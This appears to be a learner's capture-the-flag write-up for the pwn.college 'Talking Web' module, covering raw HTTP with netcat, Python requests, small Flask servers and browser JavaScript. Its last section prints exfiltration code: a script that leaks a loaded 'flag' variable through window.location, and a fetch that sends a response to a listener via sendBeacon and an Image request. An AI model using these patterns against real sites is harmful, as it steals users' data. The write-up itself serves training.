# Talking Web

> **Module:** [Talking Web](https://pwn.college/fundamentals/talking-web/) · **Dojo:** [Fundamentals](https://pwn.college/fundamentals/)

Sending raw HTTP requests, scripting clients with Python `requests`, hosting Flask servers, following redirects, and exfiltrating flags via browser JavaScript—reconstructed from `/home/hacker` and `.python_history`.

---

## Overview

| Artifact | Technique / Concept |
| :--- | :--- |
| `~/the-flag` | Raw HTTP/1.1 `GET` request via `nc` |
| `~/.python_history` & `~/httpredirects.py` | Querying endpoints and inspecting status codes with `requests` |
| `~/localhost.py` | Local Flask server enforcing a `Firefox` `User-Agent` header |
| `~/redirect.py` | Flask HTTP redirector to `http://challenge.localhost:80/evaluate` |
| `~/solve.html` | Two-stage `<script>` load + `window.location` leak of `flag` |
| `~/public_html/solve.html` | `fetch()` `POST` + `sendBeacon` / `Image` exfiltration |

---

## 1. Raw HTTP with Netcat (`~/the-flag`)

```bash
nc challenge.localhost 80 -v << 'EOF'
GET / HTTP/1.1
Host: challenge.localhost:80
EOF
```

HTTP/1.1 requires the `Host` header and a terminating blank line (`\r\n\r\n`).

---

## 2. Python `requests` (`.python_history`, `~/httpredirects.py`)

```python
import requests

r = requests.get("http://127.0.0.1")
print(r.status_code, r.text)
```

---

## 3. Local Flask Servers (`~/localhost.py`, `~/redirect.py`)

### User-Agent Validation (`~/localhost.py`)

```python
#!/opt/pwn.college/python

import flask
import os

app = flask.Flask(__name__)


@app.route("/", methods=["GET"])
def challenge():
    if "Firefox" not in flask.request.headers.get("User-Agent"):
        flask.abort(400, "You are using an incorrect client to access this resource!")

    return f"""
        <html>
          <head><title>Talking Web</title></head>
        <body>
          <h1>Great job!</h1>
          <p>{open("/flag").read().strip()}</p>
        </body>
        </html>
    """


app.secret_key = os.urandom(8)
app.run("challenge.localhost", 1337)
```

### HTTP Redirector (`~/redirect.py`)

```python
#!/opt/pwn.college/python

import flask
import os

app = flask.Flask(__name__)

@app.route("/", methods=["GET"])
def challenge():
    return flask.redirect("http://challenge.localhost:80/evaluate")

if __name__ == "__main__":
    app.secret_key = os.urandom(8)
    app.run("0.0.0.0", 1337)
```

---

## 4. Browser & JavaScript Exfiltration (`~/solve.html`, `~/public_html/solve.html`)

### Two-Stage Script Variable Leak (`~/solve.html`)

```html
<!-- Tag 1: Loads the script that creates the 'flag' variable -->
<script src="http://challenge.localhost:80/solve"></script>

<!-- Tag 2: Runs after Tag 1 loads and leaks the variable -->
<script>
    window.location = "http://challenge.localhost:80/leak?flag=" + flag;
</script>
```

### `fetch()` `POST` + Out-of-Band Leak (`~/public_html/solve.html`)

```html
<!DOCTYPE html>
<html>
<head><title>Solve</title></head>
<body>
<script>
const params = new URLSearchParams();
params.append("hash", "ayuxjmke");
params.append("credential", "mywcpzko");
params.append("secret", "ctoteldy");

fetch("http://challenge.localhost:80/challenge", {
    method: "POST",
    body: params
})
.then(res => res.text())
.then(flag => {
    navigator.sendBeacon("http://127.0.0.1:1337/?flag=" + encodeURIComponent(flag));
    new Image().src = "http://127.0.0.1:1337/?flag=" + encodeURIComponent(flag);
})
.catch(err => {
    new Image().src = "http://127.0.0.1:1337/?err=" + encodeURIComponent(err);
});
</script>
</body>
</html>
```
